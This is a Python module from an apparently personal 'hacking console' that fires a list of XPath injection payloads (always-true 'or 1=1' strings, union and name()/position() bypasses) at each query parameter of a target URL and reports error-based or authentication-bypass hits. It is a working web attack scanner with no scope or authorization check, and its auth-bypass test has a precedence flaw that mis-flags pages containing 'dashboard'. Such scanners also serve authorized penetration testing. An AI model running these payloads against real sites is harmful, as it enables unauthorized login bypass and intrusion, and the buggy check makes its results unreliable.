# Wanda — personal hacking console
# Created by Saintpeters11 (@Saintp304)
# github.com/saintp304/wanda  ·  © 2026
# MIT license — keep this credit in all copies or derivatives

# modules/web_xpath.py — NEW FILE. XPath injection detection.
import urllib.parse
import time
from core.colors import C, module, info, found, warn, err, success, divider
from core.http import get_client

MODULE_INFO = {
    "name": "web_xpath",
    "category": "web",
    "description": "XPath injection — auth bypass + error-based",
    "author": "Saintpeters11 (@Saintp304)",
}
OPTIONS = {
    "TARGET": None,
    "PARAM": "",
    "DELAY": "0.3",
    "EXPAND": "yes",
}
REQUIRED = ["TARGET"]

# XPath payloads
PAYLOADS = [
    ("' or '1'='1", "auth bypass"),
    ("' or 1=1 or '", "auth bypass"),
    ("' or '1'='1' or 'a'='a", "auth bypass"),
    ("' or '' = '", "true bypass"),
    (") or (1=1", "parenthesis escape"),
    ("' or position()=1 or '", "position bypass"),
    ("x' or name()='username' or 'x'='y", "name() bypass"),
    ("'] | //* | //*['", "union"),
    ("' and count(/*)=1 and '1'='1", "count bypass"),
    ("' or string-length(name(/*[1]))=1 and '1'='1", "string-length check"),
]

ERROR_MARKERS = [
    "xpath", "xpathexception", "xml", "xslt", "invalid expression",
    "expecting", "attribute", "parse error", "namespace", "domdocument",
]


def _test(client, url, param, payload):
    parsed = urllib.parse.urlparse(url)
    qs = {k: (v[0] if v else "") for k, v in urllib.parse.parse_qs(parsed.query, keep_blank_values=True).items()}
    qs[param] = payload
    base = urllib.parse.urlunparse(parsed._replace(query=""))
    try:
        r = client.get(base + "?" + urllib.parse.urlencode(qs), timeout=10)
        return r
    except Exception:
        return None


def run(options, findings=None):
    given = options["TARGET"].strip()
    param_opt = options.get("PARAM", "").strip()
    expand = options.get("EXPAND", "yes").lower() == "yes"

    client = get_client(findings.workspace if findings else "default")
    module("XPATH INJECTION")
    info(f"Target: {given}")

    if expand and findings:
        targets = [u for u in findings.expand_targets(given, mode="urls") if "?" in u]
        if not targets:
            targets = [given]
    else:
        targets = [given]

    parsed = urllib.parse.urlparse(targets[0])
    params = [param_opt] if param_opt else list(urllib.parse.parse_qs(parsed.query).keys())
    if not params:
        params = ["username", "user", "search", "query", "id", "name", "q"]
        info(f"no params — trying common")

    divider()
    info(f"{len(params)} param(s) x {len(PAYLOADS)} payload(s)")

    r0 = client.get(targets[0], timeout=10)
    base_len = len(r0.body) if r0.ok else 0
    hits = 0

    for target in targets[:10]:
        for param in params:
            for payload, kind in PAYLOADS:
                r = _test(client, target, param, payload)
                if not r or not r.ok:
                    continue
                if r.status != 200:
                    continue
                low = (r.body or "").lower()
                if any(m in low for m in ERROR_MARKERS):
                    found(f"XPath error: {param} = {payload!r}")
                    hits += 1
                    if findings:
                        findings.add_vuln({
                            "type": "xpath_error",
                            "url": target,
                            "param": param,
                            "detail": f"payload {payload!r} triggered XPath error",
                        }, severity="MEDIUM")
                    break
                # auth bypass
                if abs(len(r.body) - base_len) > 200 and "welcome" in low or "dashboard" in low:
                    found(f"XPath auth bypass: {param} = {payload!r}")
                    hits += 1
                    if findings:
                        findings.add_vuln({
                            "type": "xpath_auth_bypass",
                            "url": target,
                            "param": param,
                            "detail": f"payload {payload!r}",
                        }, severity="HIGH")
                    break

    divider()
    if hits:
        success(f"XPath injection — {hits} finding(s)")
    else:
        info("XPath injection — no detection")
